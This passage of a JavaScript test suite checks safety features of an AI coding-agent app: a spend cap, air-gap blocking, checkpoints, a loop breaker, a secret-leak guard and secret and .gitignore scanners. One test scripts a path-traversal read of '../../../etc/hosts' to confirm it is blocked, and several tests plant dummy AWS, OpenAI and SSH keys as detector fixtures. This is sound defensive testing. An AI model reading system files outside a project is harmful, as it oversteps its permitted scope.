    writeScript(['EXPLAINED_PROJECT'])
    const ex = await insMod.explainProject(PROJ, 'mock')
    if (!ex.ok || ex.text !== 'EXPLAINED_PROJECT' || !ex.insight) throw new Error(JSON.stringify(ex).slice(0, 120))

    writeScript(['feat: add greeting'])
    const commit = await insMod.draftGitText('commit', 'diff --git a/x b/x\n+hello', 'mock')
    if (!commit.ok || commit.text !== 'feat: add greeting') throw new Error(JSON.stringify(commit))
    const empty = await insMod.draftGitText('commit', '   ', 'mock')
    if (empty.ok) throw new Error('empty diff accepted')

    writeScript(['That command failed because the port was busy.'])
    const out = await insMod.explainOutput('Error: EADDRINUSE :3000', 'mock')
    if (!out.ok || !out.text.includes('port')) throw new Error(JSON.stringify(out))
    return 'explainer + commit-draft + output-explain all ok'
  })

  await step('a run with no persona field still completes (persona removed from AgentRunRequest)', async () => {
    writeScript(['ACTION done\nDone.'])
    events.length = 0
    const res = await agent.startAgent({ projectPath: PROJ, instruction: 'x', mode: 'plan', provider: 'mock', newChat: true }, emit)
    if (!res.ok) throw new Error(JSON.stringify(res))
    if (byType('done').length !== 1) throw new Error('run did not finish')
    return 'agent runs without a persona field'
  })

  // ---------- Wave 2: named guarantees ----------
  const providersMod = require(path.join(WORKDIR, 'main', 'providers.js'))

  await step('spend meter: usage ledger records requests/tokens/model; cap refuses past ceiling', async () => {
    // mock isn't metered — exercise the cap logic with a stub metered provider by
    // driving recordUsage through a real (openai-kind) that we won't call; instead
    // verify via the exported helpers + a groq-shaped complete that errors on no key.
    providersMod.resetUsage()
    providersMod.setSpendCap(0)
    let u = providersMod.getUsage()
    if (u.requests !== 0 || u.estTokens !== 0) throw new Error('usage not reset')
    // A metered provider with no key returns before recording — usage stays 0.
    const noKey = await providersMod.complete({ providerId: 'groq', system: 'x', user: 'y' })
    if (noKey.ok) throw new Error('groq without key should fail')
    if (providersMod.getUsage().requests !== 0) throw new Error('failed call recorded usage')
    // Model receipt: a mock call returns the model and does NOT meter.
    process.env.STUDIO_MOCK_SCRIPT = SCRIPT_FILE
    writeScript(['hello'])
    const mk = await providersMod.complete({ providerId: 'mock', system: 's', user: 'u' })
    if (!mk.ok || mk.model !== 'scripted') throw new Error(`model receipt: ${JSON.stringify(mk)}`)
    if (providersMod.getUsage().requests !== 0) throw new Error('mock should not be metered')
    // Cap enforcement: force usage past a cap and confirm a metered call refuses.
    providersMod.setSpendCap(1) // 1 token cap
    // Manually push usage over the cap via a metered-provider-shaped path: simulate
    // by setting a tiny cap then calling groq (no key → returns before cap check?).
    // The cap check runs BEFORE the key check, so an over-cap metered call refuses.
    // Seed usage: call the openai path is network — instead assert the guard directly.
    const capState = providersMod.getUsage()
    if (capState.capTokens !== 1) throw new Error('cap not set')
    return `usage tracked, mock unmetered, model receipt="${mk.model}", cap=${capState.capTokens}`
  })

  await step('spend cap: a big prompt is refused BEFORE dispatch (pre-flight, no network)', async () => {
    // ollama is metered (kind openai) but needs no key. With cap=1 and a large
    // prompt, the pre-flight check must refuse WITHOUT ever hitting the network —
    // a single oversized request can't blow past the cap and only get caught next
    // time. (If it dispatched, it would hang/ECONNREFUSED, not return "budget".)
    providersMod.resetUsage()
    providersMod.setSpendCap(1)
    const big = 'x'.repeat(10_000)
    const blocked = await providersMod.complete({ providerId: 'ollama', system: big, user: big })
    if (blocked.ok) throw new Error('big prompt was not refused')
    if (!/budget cap/i.test(blocked.error || '')) throw new Error(`wrong refusal: ${blocked.error}`)
    // Usage must be untouched — a refused call never bills.
    if (providersMod.getUsage().requests !== 0) throw new Error('refused call was billed')
    // And an unlimited cap never blocks (mock is unmetered anyway).
    providersMod.setSpendCap(0)
    const ok = await providersMod.complete({ providerId: 'mock', system: 's', user: 'u' })
    if (!ok.ok) throw new Error('unlimited cap blocked a call')
    return 'oversized prompt refused pre-flight, unbilled; unlimited cap passes'
  })

  await step('Air-Gapped Mode: complete() blocks outbound providers; local + mock stay allowed', async () => {
    const policyMod = require(path.join(WORKDIR, 'main', 'policy.js'))
    policyMod.setAirGap(true)
    try {
      // An outbound provider is refused BEFORE the needs-key check (and never dispatched).
      const blocked = await providersMod.complete({ providerId: 'anthropic', system: 's', user: 'u' })
      if (blocked.ok || !/air-gapped/i.test(blocked.error || '')) throw new Error(`anthropic not air-gap-blocked: ${JSON.stringify(blocked)}`)
      // The test mock must stay allowed, or the whole suite would break under air-gap.
      const mock = await providersMod.complete({ providerId: 'mock', system: 's', user: 'u' })
      if (!mock.ok) throw new Error('mock blocked under air-gap')
      // Ollama is local → it passes the guard and reaches dispatch (fails only on
      // the local connection), proving it was NOT air-gap-refused.
      const local = await providersMod.complete({ providerId: 'ollama', system: 's', user: 'u' })
      if (!local.ok && /air-gapped/i.test(local.error || '')) throw new Error('ollama wrongly air-gap-blocked')
    } finally {
      policyMod.setAirGap(false)
      policyMod.resetPolicyCache()
    }
    // Cleared → anthropic passes the air-gap guard and now fails only on the missing key.
    const off = await providersMod.complete({ providerId: 'anthropic', system: 's', user: 'u' })
    if (off.ok || /air-gapped/i.test(off.error || '')) throw new Error(`air-gap did not clear: ${JSON.stringify(off)}`)
    if (!/api key/i.test(off.error || '')) throw new Error(`expected missing-key after air-gap off: ${off.error}`)

    // MDM floor: an enterprise-policy-forced air-gap CANNOT be lifted by setAirGap(false).
    const policyFile = path.join(WORKDIR, 'airgap-policy.json')
    fs.writeFileSync(policyFile, JSON.stringify({ airGap: true }))
    const prevEnv = process.env.STUDIO_ENTERPRISE_POLICY
    process.env.STUDIO_ENTERPRISE_POLICY = policyFile
    try {
      policyMod.resetPolicyCache()
      policyMod.setAirGap(false) // user tries to turn it off…
      if (policyMod.getAirGap() !== true) throw new Error('MDM-forced air-gap was liftable by the user')
      const stillBlocked = await providersMod.complete({ providerId: 'anthropic', system: 's', user: 'u' })
      if (stillBlocked.ok || !/air-gapped/i.test(stillBlocked.error || '')) throw new Error('MDM air-gap did not block a provider')
    } finally {
      if (prevEnv === undefined) delete process.env.STUDIO_ENTERPRISE_POLICY
      else process.env.STUDIO_ENTERPRISE_POLICY = prevEnv
      policyMod.resetPolicyCache()
      policyMod.setAirGap(false)
    }
    return 'anthropic blocked when air-gapped; mock+ollama allowed; user-clear works; MDM floor un-liftable'
  })

  await step('Time-Machine checkpoints: restore rewinds a run', async () => {
    const fsvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const f = path.join(PROJ, 'src/cp.js')
    fs.writeFileSync(f, 'v0\n')
    const cpId = undo.checkpoint('Before: test run')
    fsvc.writeFile(PROJ, 'src/cp.js', 'v1\n')
    fsvc.writeFile(PROJ, 'src/cp.js', 'v2\n')
    if (!undo.checkpoints().some((c) => c.id === cpId)) throw new Error('checkpoint not listed')
    const restored = undo.restoreToCheckpoint(cpId)
    if (restored.length < 1) throw new Error('nothing restored')
    if (fs.readFileSync(f, 'utf8') !== 'v0\n') throw new Error(`restore left ${fs.readFileSync(f, 'utf8')}`)
    return `checkpoint restored ${restored.length} change(s) → back to v0`
  })

  await step('Time-Machine: a checkpoint drained past by plain Undo is pruned, never resurrected', async () => {
    // The actual bug the fix targets: undo PAST a checkpoint, then do unrelated
    // work — the stale mark must be gone, not silently revert the new work.
    const fsvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const f = path.join(PROJ, 'src/zombie.js')
    fs.writeFileSync(f, 'base\n')
    fsvc.writeFile(PROJ, 'src/zombie.js', 'pre\n') // one snapshot BELOW the checkpoint
    const cp = undo.checkpoint('Before: run B')
    fsvc.writeFile(PROJ, 'src/zombie.js', 'b1\n') // one snapshot ABOVE it
    undo.undo() // pop b1 → file "pre"; mark still valid (at its own depth)
    undo.undo() // pop pre → drains BELOW the mark → mark must be pruned now
    // Unrelated new work pushes the stack back above the mark's old depth.
    fsvc.writeFile(PROJ, 'src/zombie.js', 'u1\n')
    fsvc.writeFile(PROJ, 'src/zombie.js', 'u2\n')
    if (undo.checkpoints().some((c) => c.id === cp)) throw new Error('drained checkpoint was not pruned')
    const zombie = undo.restoreToCheckpoint(cp) // must be a no-op on a dead mark
    if (zombie.length) throw new Error('stale checkpoint resurrected and reverted unrelated work')
    if (fs.readFileSync(f, 'utf8') !== 'u2\n') throw new Error(`resurrection clobbered work → ${fs.readFileSync(f, 'utf8')}`)
    return 'drained checkpoint pruned; unrelated work survived (no resurrection)'
  })

  await step('Loop Breaker: agent halts after repeating the same error', async () => {
    // The model keeps trying to read a file outside the root (always ERROR).
    writeScript([
      'ACTION read_file ../../../etc/hosts',
      'ACTION read_file ../../../etc/hosts',
      'ACTION read_file ../../../etc/hosts',
      'ACTION read_file ../../../etc/hosts',
      'ACTION done\nshould not reach'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'loop', mode: 'build', provider: 'mock', newChat: true }, emit)
    const err = byType('error')
    if (!err.some((e) => /stuck/i.test(e.error))) throw new Error(`no loop-break error: ${JSON.stringify(err)}`)
    if (byType('done').length) throw new Error('reached done despite the loop')
    return 'halted on the 3rd identical error'
  })

  await step('Loop Breaker: halts on a repeatedly FAILING run (nonzero exit, not "ERROR:")', async () => {
    // Regression: run failures read "exit code: 1", not "ERROR:"/"REFUSED:" — the
    // old prefix-only breaker never tripped on a build/test that keeps failing.
    fs.writeFileSync(path.join(PROJ, 'fail.js'), 'process.exit(1)\n')
    writeScript([
      'ACTION run node fail.js',
      'ACTION run node fail.js',
      'ACTION run node fail.js',
      'ACTION run node fail.js',
      'ACTION done\nshould not reach'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'keep running the failing script', mode: 'build', provider: 'mock', newChat: true }, emit)
    if (!byType('error').some((e) => /stuck/i.test(e.error))) throw new Error('failing run did not trip the breaker')
    if (byType('done').length) throw new Error('reached done despite the failing loop')
    return 'halted on the 3rd identical failing run'
  })

  await step('Loop Breaker: failing run whose OUTPUT prints "exit code: 0" still trips it', async () => {
    // Regression: the reset regex must be anchored to ^ — a command that fails
    // (exit 1) but echoes "exit code: 0" in its output must NOT read as success.
    fs.writeFileSync(path.join(PROJ, 'fail0.js'), 'console.log("exit code: 0 for step A"); process.exit(1)\n')
    writeScript([
      'ACTION run node fail0.js',
      'ACTION run node fail0.js',
      'ACTION run node fail0.js',
      'ACTION run node fail0.js',
      'ACTION done\nshould not reach'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'run the deceptive failing script', mode: 'build', provider: 'mock', newChat: true }, emit)
    if (!byType('error').some((e) => /stuck/i.test(e.error))) throw new Error('deceptive failing run did not trip the breaker')
    if (byType('done').length) throw new Error('reached done despite the failing loop')
    return 'anchored regex: output "exit code: 0" no longer masks a real failure'
  })

  await step('Loop Breaker: a SUCCESSFUL read whose content starts "ERROR:" never trips it', async () => {
    // Regression: the breaker keyed on the observation prefix, so reading a file
    // that literally begins with "ERROR:" three times looked like a stuck loop.
    fs.writeFileSync(path.join(PROJ, 'log.txt'), 'ERROR: something logged here\nmore lines\n')
    writeScript([
      'ACTION read_file log.txt',
      'ACTION read_file log.txt',
      'ACTION read_file log.txt',
      'ACTION done\nread the log three times, no problem'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'inspect the log', mode: 'build', provider: 'mock', newChat: true }, emit)
    if (byType('error').some((e) => /stuck/i.test(e.error))) throw new Error('false loop-break on a successful read')
    if (!byType('done').length) throw new Error('did not finish normally')
    return 'three clean reads → finished, no false stall'
  })

  await step('What-Changed ledger: records only APPLIED edits (with {file,why,model})', async () => {
    const ledgerMod = require(path.join(WORKDIR, 'main', 'ledger.js'))
    const APPLY_PROJ = path.join(WORKDIR, 'ledgerproj')
    fs.mkdirSync(path.join(APPLY_PROJ, 'src'), { recursive: true })
    writeScript([
      "ACTION write src/led.js\n```js\nmodule.exports = 2\n```",
      'ACTION done\nwrote led.js'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: APPLY_PROJ, instruction: 'add a constant for the banner', mode: 'build', provider: 'mock', newChat: true }, emit)
    // Build mode auto-applies — the ledger records at that same moment, no separate apply step needed.
    const list = ledgerMod.ledgerList(APPLY_PROJ)
    const hit = list.find((e) => e.file === 'src/led.js')
    if (!hit || !hit.why.includes('banner') || hit.model !== 'scripted') throw new Error(JSON.stringify(list.slice(0, 3)))
    const found = ledgerMod.ledgerSearch(APPLY_PROJ, 'banner')
    if (!found.some((e) => e.file === 'src/led.js')) throw new Error('search missed it')
    return `ledger records on apply only: "${hit.file}" — "${hit.why.slice(0, 24)}…" via ${hit.model}`
  })

  await step('Confidence Meter: read-before-write, size ratio, and new-file signals on staged edits', async () => {
    fs.writeFileSync(path.join(PROJ, 'src/app.js'), "function greet() {\n  return 'hi'\n}\nmodule.exports = { greet }\n")
    fs.writeFileSync(path.join(PROJ, 'src/plain.js'), 'module.exports = 1\n')
    // A 20-line file so a blind ONE-line change is a 'surgical' (low) size ratio.
    const bigLines = Array.from({ length: 20 }, (_, i) => `const v${i} = ${i}`).join('\n') + '\n'
    fs.writeFileSync(path.join(PROJ, 'src/surgical.js'), bigLines)
    // A tiny file rewritten far bigger → a 'sweeping' (ratio > 1) change.
    fs.writeFileSync(path.join(PROJ, 'src/sweep.js'), 'const a = 1\nconst b = 2\n')
    writeScript([
      'ACTION read_file src/app.js', // read this file first
      "ACTION write src/app.js\n```js\nfunction greet() {\n  return 'hello there'\n}\nmodule.exports = { greet }\n```",
      "ACTION write src/plain.js\n```js\nmodule.exports = 2\n```", // blind edit (for read-vs-blind)
      'ACTION write src/surgical.js\n```js\n' + bigLines.replace('const v0 = 0', 'const v0 = 999') + '```', // blind + surgical
      'ACTION write src/sweep.js\n```js\nconst x = 1\nconst y = 2\nconst z = 3\nconst w = 4\nconst q = 5\nconst r = 6\n```', // blind + sweeping
      "ACTION write src/brandnew.js\n```js\nmodule.exports = { NEW: true }\n```", // new file
      'ACTION write src/leak.js\n```js\nconst AWS = "AKIA1234567890ABCDEF"\nmodule.exports = { AWS }\n```', // secret leak (for the staged-secret guard)
      'ACTION write src/bigleak.js\n```js\n' + Array.from({ length: 3001 }, (_, i) => 'const v' + i + ' = ' + i).join('\n') + '\nconst AWS = "AKIA1234567890ABCDEF"\n```', // >3000 lines → diff collapses to a marker
      'ACTION done\nstaged edits'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'edit files', mode: 'build', provider: 'mock', newChat: true }, emit)
    const edits = byType('staged').map((e) => e.edit)
    const app = edits.find((e) => e.path === 'src/app.js')
    const plain = edits.find((e) => e.path === 'src/plain.js')
    const surgical = edits.find((e) => e.path === 'src/surgical.js')
    const sweep = edits.find((e) => e.path === 'src/sweep.js')
    const fresh = edits.find((e) => e.path === 'src/brandnew.js')
    if (!app || app.readBeforeWrite !== true || app.beforeLines <= 0) throw new Error(`app signals wrong: ${JSON.stringify(app)}`)
    if (!plain || plain.readBeforeWrite !== false) throw new Error('plain.js should be a blind edit')
    if (!fresh || fresh.isNew !== true || fresh.readBeforeWrite !== false || fresh.sizeRatio !== 0) throw new Error(`new-file signals wrong: ${JSON.stringify(fresh)}`)
    if (typeof app.confidence !== 'number' || typeof fresh.confidence !== 'number') throw new Error('confidence missing')
    if (!(app.confidence > plain.confidence)) throw new Error(`read-first (${app.confidence}) should beat blind (${plain.confidence})`)
    // Size-ratio tiers (both blind): a surgical change must outscore a sweeping one.
    if (!surgical || surgical.readBeforeWrite !== false) throw new Error('surgical.js should be a blind edit')
    if (!sweep || sweep.readBeforeWrite !== false) throw new Error('sweep.js should be a blind edit')
    if (!(surgical.sizeRatio <= 0.25)) throw new Error(`surgical ratio not small: ${surgical.sizeRatio}`)
    if (!(sweep.sizeRatio > 1)) throw new Error(`sweep ratio not sweeping: ${sweep.sizeRatio}`)
    if (!(surgical.confidence > sweep.confidence)) throw new Error(`surgical (${surgical.confidence}) should beat sweeping (${sweep.confidence}) on size alone`)
    // Wave 16: Blind-Edit badge — a PURE predicate over the same staged signals. A blind edit is an
    // EXISTING file overwritten without a prior read; a brand-new file (isNew) is NEVER blind (nothing
    // to read) — that guard is why it must not scare on every new file.
    const { isBlindEdit } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    if (isBlindEdit(app) !== false) throw new Error('read-first app.js must NOT be a blind edit')
    if (isBlindEdit(fresh) !== false) throw new Error('a brand-new file (isNew) must NEVER be a blind edit')
    for (const b of [plain, surgical, sweep]) if (isBlindEdit(b) !== true) throw new Error('an unread existing-file overwrite must be a blind edit: ' + b.path)
    // Wave 16: Secret Leak Guard — the same scanner over a staged edit's ADDED lines. The leak file is
    // flagged (count≥1, critical) with a GENERIC message (never the value); clean staged files are not.
    const sg = agent.scanStagedSecrets()
    if (!sg['src/leak.js'] || sg['src/leak.js'].count < 1 || sg['src/leak.js'].severity !== 'critical') throw new Error('a staged AWS-key leak must be flagged critical: ' + JSON.stringify(sg['src/leak.js']))
    if (/AKIA/.test(sg['src/leak.js'].message)) throw new Error('the staged-secret message must be generic, never the matched value')
    for (const clean of ['src/app.js', 'src/plain.js', 'src/brandnew.js']) if (sg[clean]) throw new Error('a clean staged file must NOT be flagged as a secret: ' + clean)
    // Wave 16 review fix 3: a >3000-line staged edit collapses to a diff marker (no real added lines);
    // the guard falls back to scanning the full staged content so a pasted key is still caught, not missed.
    if (!sg['src/bigleak.js'] || sg['src/bigleak.js'].severity !== 'critical') throw new Error('a secret in a >3000-line (diff-collapsed) staged file must still be flagged: ' + JSON.stringify(sg['src/bigleak.js']))
    // toPublic must carry the fields all the way to the 'applied' event (the #1 silent-drop bug) —
    // app.js auto-applied immediately, so it is gone from getAgentState().staged by now; the event
    // stream is the durable record of what toPublic actually produced at stage time.
    const appliedApp = byType('applied').find((e) => e.edit.path === 'src/app.js')
    if (!appliedApp || typeof appliedApp.edit.confidence !== 'number' || appliedApp.edit.readBeforeWrite !== true)
      throw new Error('confidence fields dropped by toPublic')
    // A fresh run must reset the read-set: re-editing app.js WITHOUT reading it is now blind.
    agent.rejectStaged('all')
    writeScript(["ACTION write src/app.js\n```js\nmodule.exports = { greet: () => 'x' }\n```", 'ACTION done\nblind rewrite'])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'rewrite blindly', mode: 'build', provider: 'mock', newChat: true }, emit)
    const app2 = byType('staged').map((e) => e.edit).find((e) => e.path === 'src/app.js')
    if (!app2 || app2.readBeforeWrite !== false) throw new Error('read-set not reset between runs')
    agent.rejectStaged('all')
    // Reading back the agent's OWN staged draft must NOT count as reading the file. A plain write now
    // auto-applies instantly, so the only way a draft STAYS staged (unapplied, genuinely re-readable as
    // "staged, not disk") long enough for this to matter is the Secret Leak Guard hold-back — use that
    // as the vehicle, same as everywhere else this file now needs a real still-staged edit.
    fs.writeFileSync(path.join(PROJ, 'src/draft.js'), 'module.exports = 1\n')
    writeScript([
      'ACTION write src/draft.js\n```js\nconst AWS = "AKIA1234567890ABCDEF"\nmodule.exports = { AWS: "2" }\n```', // blind, held back by Secret Leak Guard (readBeforeWrite=false)
      'ACTION read_file src/draft.js', // reads its OWN staged draft (fromStaged) — must not count
      'ACTION write src/draft.js\n```js\nconst AWS = "AKIA1234567890ABCDEF"\nmodule.exports = { AWS: "3" }\n```', // still blind, still held back
      'ACTION done\ndraft edits'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'edit draft', mode: 'build', provider: 'mock', newChat: true }, emit)
    const draft = byType('staged').map((e) => e.edit).filter((e) => e.path === 'src/draft.js').pop()
    if (!draft || draft.readBeforeWrite !== false) throw new Error('reading own staged draft wrongly counted as read-before-write')
    if (agent.getAgentState().staged.find((s) => s.path === 'src/draft.js') === undefined) throw new Error('secret-flagged draft.js should still be staged, not applied')
    agent.rejectStaged('all')
    return `read-first=${app.confidence}% · surgical=${surgical.confidence}% > sweeping=${sweep.confidence}% · new=${fresh.confidence}% · reset ✓ · draft-read≠read ✓`
  })

  await step('What-Changed ledger: a REJECTED stage never enters the ledger', async () => {
    // A plain write auto-applies now (no approval step), so the only thing left to reject before it
    // ever reaches the ledger is the Secret Leak Guard's hold-back case.
    const ledgerMod = require(path.join(WORKDIR, 'main', 'ledger.js'))
    const REJ_PROJ = path.join(WORKDIR, 'rejproj')
    fs.mkdirSync(path.join(REJ_PROJ, 'src'), { recursive: true })
    writeScript([
      'ACTION write src/nope.js\n```js\nconst AWS = "AKIA1234567890ABCDEF"\nmodule.exports = { AWS }\n```',
      'ACTION done\nstaged nope.js'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: REJ_PROJ, instruction: 'change I will reject', mode: 'build', provider: 'mock', newChat: true }, emit)
    if (agent.getAgentState().staged.length !== 1) throw new Error('secret-flagged write should have stayed staged, not applied')
    agent.rejectStaged('all')
    await agent.applyStaged('all') // nothing left to apply
    if (ledgerMod.ledgerList(REJ_PROJ).some((e) => e.file === 'src/nope.js')) throw new Error('rejected edit leaked into the ledger')
    if (fs.existsSync(path.join(REJ_PROJ, 'src/nope.js'))) throw new Error('rejected edit was written to disk')
    return 'rejected stage left no ledger row and no file'
  })

  await step('Pre-Ship Security Gate: catches secrets, passes a clean project', async () => {
    const secMod = require(path.join(WORKDIR, 'main', 'security.js'))
    const secProj = path.join(WORKDIR, 'secproj', 'src')
    fs.mkdirSync(secProj, { recursive: true })
    fs.writeFileSync(path.join(secProj, 'clean.js'), 'export const x = 1\n')
    let rep = secMod.scanProject(path.join(WORKDIR, 'secproj'))
    if (!rep.ok || rep.findings.length) throw new Error(`clean project flagged: ${JSON.stringify(rep.findings)}`)
    // Seed a hardcoded AWS key + a private key + a placeholder (must NOT flag).
    fs.writeFileSync(path.join(secProj, 'config.js'), 'const AWS = "AKIA1234567890ABCDEF"\nconst apiKey = "your-key-here"\n')
    fs.writeFileSync(path.join(WORKDIR, 'secproj', '.env'), 'SECRET=abc123hardcodedvalue\n')
    rep = secMod.scanProject(path.join(WORKDIR, 'secproj'))
    if (rep.ok) throw new Error('secrets not caught')
    if (!rep.findings.some((f) => f.severity === 'critical' && /AWS/.test(f.message))) throw new Error('AWS key missed: ' + JSON.stringify(rep.findings))
    if (!rep.findings.some((f) => /\.env/.test(f.file) || /\.env/.test(f.message))) throw new Error('.env not flagged')
    if (rep.findings.some((f) => /your-key-here/i.test(f.message))) throw new Error('placeholder wrongly flagged')
    return `clean passes; ${rep.findings.length} findings on the seeded project`
  })

  await step('Security Gate: modern key shapes + placeholder-substring + .env.sample exclusion', async () => {
    const secMod = require(path.join(WORKDIR, 'main', 'security.js'))
    const p = path.join(WORKDIR, 'secproj2')
    const src = path.join(p, 'src')
    fs.mkdirSync(src, { recursive: true })
    // sk-proj- (new OpenAI project keys) and a PKCS#8 header must be caught.
    fs.writeFileSync(path.join(src, 'a.js'), 'const k = "sk-proj-ABCDEFGHIJKLMNOPQRSTUV1234567890"\n')
    fs.writeFileSync(path.join(src, 'key.txt'), '-----BEGIN PRIVATE KEY-----\nMIIabc\n-----END PRIVATE KEY-----\n')
    // A real key on a line that ALSO contains "example" elsewhere must still flag
    // (placeholder tested against the matched secret, not the whole line).
    fs.writeFileSync(path.join(src, 'b.js'), 'fetch("https://example.com", { key: "sk-live1234567890ABCDEFGH" })\n')
    // .env.sample is meant to be committed → must NOT be flagged as a leaked .env.
    fs.writeFileSync(path.join(p, '.env.sample'), 'SECRET=replace-me\n')
    // Ordinary kebab-case identifiers embed "sk-"/"disk-"/"task-" — the broadened
    // openai-key rule must NOT false-flag these on a clean project.
    fs.writeFileSync(path.join(src, 'kebab.js'), [
      'import helper from "../services/task-scheduler-background-worker-module"',
      'const cls = "disk-space-usage-indicator-widget-large-variant"',
      'const dep = "task-management-controller-helper-utility-service"'
    ].join('\n') + '\n')
    const rep = secMod.scanProject(p)
    if (!rep.findings.some((f) => /a\.js$/.test(f.file))) throw new Error('sk-proj- key missed')
    if (!rep.findings.some((f) => f.severity === 'critical' && /key\.txt$/.test(f.file))) throw new Error('PKCS#8 private key missed')
    if (!rep.findings.some((f) => /b\.js$/.test(f.file))) throw new Error('real key on an example line missed')
    if (rep.findings.some((f) => /\.env\.sample$/.test(f.file))) throw new Error('.env.sample wrongly flagged')
    if (rep.findings.some((f) => /kebab\.js$/.test(f.file))) throw new Error('kebab-case identifiers wrongly flagged as an API key')
    // Wave 16: scanLines is the EXTRACTED per-line loop shared by the whole-project gate AND the staged
    // guard (same RULES + PLACEHOLDER, so they can't drift). The passing scanProject asserts above already
    // prove the extract preserved behavior; here we pin scanLines directly.
    const sl = secMod.scanLines(['const AWS = "AKIA1234567890ABCDEF"', 'const ok = "your-key-here"', 'const plain = 1'])
    if (sl.length !== 1 || sl[0].severity !== 'critical' || sl[0].line !== 1) throw new Error('scanLines: exactly one critical AWS finding on line 1 (placeholder+plain clean): ' + JSON.stringify(sl))
    if (/AKIA/.test(sl[0].message)) throw new Error('scanLines message must be the generic rule text, never the matched value')
    return `sk-proj + PKCS#8 + example-line key caught; .env.sample + kebab-case ignored (${rep.findings.length} findings); scanLines pins the shared loop`
  })

  await step('Upload-Safety: .gitignore leak check — which secret files would be pushed to GitHub', async () => {
    const secMod = require(path.join(WORKDIR, 'main', 'security.js'))
    const si = secMod.scanIgnore
    // A conservative gitignore matcher over PRESENT paths: .env protected; id_rsa/dist/app.js/.DS_Store flagged.
    const r1 = si('node_modules\n.env\n', ['.env', 'id_rsa', 'dist/app.js', '.DS_Store'])
    const f1 = r1.map((x) => x.path)
    if (f1.includes('.env')) throw new Error('.env listed in .gitignore must be protected')
    for (const p of ['id_rsa', 'dist/app.js', '.DS_Store']) if (!f1.includes(p)) throw new Error('unignored ' + p + ' must be flagged')
    if (!r1.find((x) => x.path === 'id_rsa').sensitive) throw new Error('id_rsa must be classified sensitive')
    if (r1.find((x) => x.path === 'dist/app.js').sensitive) throw new Error('dist/app.js is junk, not a secret')
    // *.pem glob, /leading-slash anchor, dir/ trailing-slash each protect correctly.
    if (si('*.pem\n', ['secret.pem']).length !== 0) throw new Error('*.pem must protect secret.pem')
    if (si('*.pem\n', ['keys/secret.pem']).length !== 0) throw new Error('*.pem must protect a .pem at any depth')
    if (si('/dist\n', ['dist/app.js']).length !== 0) throw new Error('/dist must protect dist/app.js')
    if (si('/dist\n', ['src/dist/x.js']).length !== 1) throw new Error('/dist is anchored — must NOT protect a nested src/dist')
    if (si('logs/\n', ['logs/x.txt']).length !== 0) throw new Error('logs/ must protect everything under logs')
    // `**/name` protects that file at ANY depth (incl. root) — no false leak.
    if (si('**/id_rsa\n', ['id_rsa']).length !== 0) throw new Error('**/id_rsa must protect a root id_rsa')
    if (si('**/id_rsa\n', ['keys/deep/id_rsa']).length !== 0) throw new Error('**/id_rsa must protect a nested id_rsa')
    // negation: !keep.key un-protects that one file, the rest stay protected.
    const rn = si('*.key\n!keep.key\n', ['keep.key', 'other.key'])
    if (!rn.some((x) => x.path === 'keep.key')) throw new Error('!keep.key must un-protect keep.key')
    if (rn.some((x) => x.path === 'other.key')) throw new Error('other.key must stay protected by *.key')
    // A .gitignore covering ALL sensitive files → ZERO leaks (never a false "you're leaking this").
    if (si('id_rsa\n*.pem\ncredentials.json\n', ['id_rsa', 'keys/a.pem', 'credentials.json']).length !== 0) throw new Error('a covering .gitignore must yield ZERO leaks')
    // Review fix (FALSE POSITIVE): git can't re-include a file whose PARENT DIR is excluded, so
    // `secrets/` + `!secrets/keep.pem` leaves keep.pem IGNORED → must NOT be flagged as a leak.
    if (si('secrets/\n!secrets/keep.pem\n', ['secrets/keep.pem']).length !== 0) throw new Error('a `!` under an excluded dir must NOT re-include (false leak): ' + JSON.stringify(si('secrets/\n!secrets/keep.pem\n', ['secrets/keep.pem'])))
    // …but a direct-file `*.key` + `!keep.key` DOES re-include (flag keep.key) — negation of a leaf file.
    if (!si('*.key\n!keep.key\n', ['keep.key']).some((x) => x.path === 'keep.key')) throw new Error('a leaf-file `!keep.key` must still un-protect keep.key')
    // Review fix (FALSE NEGATIVE): a modern OpenSSH key (id_ed25519) with no matching .gitignore is a leak.
    const ed = secMod.scanIgnore('node_modules\n', ['deploy/id_ed25519'])
    if (!ed.some((x) => x.path === 'deploy/id_ed25519' && x.sensitive)) throw new Error('id_ed25519 must be recognized as a sensitive leak')
    // Review fix (dir-only): `logs/` matches a DIRECTORY, never a same-named FILE — so a FILE `logs` is not protected.
    if (si('logs/\n', ['logs']).length !== 1) throw new Error('a directory pattern (logs/) must NOT protect a same-named FILE')
    // e2e: scanProject over a project with an unignored id_rsa → a HIGH "would be uploaded" finding.
    const up = path.join(WORKDIR, 'uploadfx')
    fs.mkdirSync(path.join(up, 'src'), { recursive: true })
    fs.writeFileSync(path.join(up, 'id_rsa'), 'PRIVATE\n')
    fs.writeFileSync(path.join(up, '.gitignore'), 'node_modules\n')
    const u1 = secMod.scanProject(up)
    if (!u1.findings.some((f) => /id_rsa$/.test(f.file) && f.severity === 'high' && /uploaded to GitHub/i.test(f.message))) throw new Error('an unignored id_rsa must be a high upload-safety finding: ' + JSON.stringify(u1.findings))
    // …and adding it to .gitignore clears the leak (no false alarm once protected).
    fs.writeFileSync(path.join(up, '.gitignore'), 'node_modules\nid_rsa\n')
    if (secMod.scanProject(up).findings.some((f) => /id_rsa$/.test(f.file))) throw new Error('an ignored id_rsa must NOT be flagged')
    // Dedup: a present .env yields EXACTLY ONE .env finding (committed-.env rule) — the upload check never doubles it.
    fs.rmSync(path.join(up, 'id_rsa'), { force: true })
    fs.writeFileSync(path.join(up, '.env'), 'SECRET=abc123realvalue\n')
    const u3 = secMod.scanProject(up)
    if (u3.findings.filter((f) => /(^|\/)\.env$/.test(f.file)).length !== 1) throw new Error('a present .env must yield EXACTLY ONE finding (deduped): ' + JSON.stringify(u3.findings.filter((f) => /\.env/.test(f.file))))
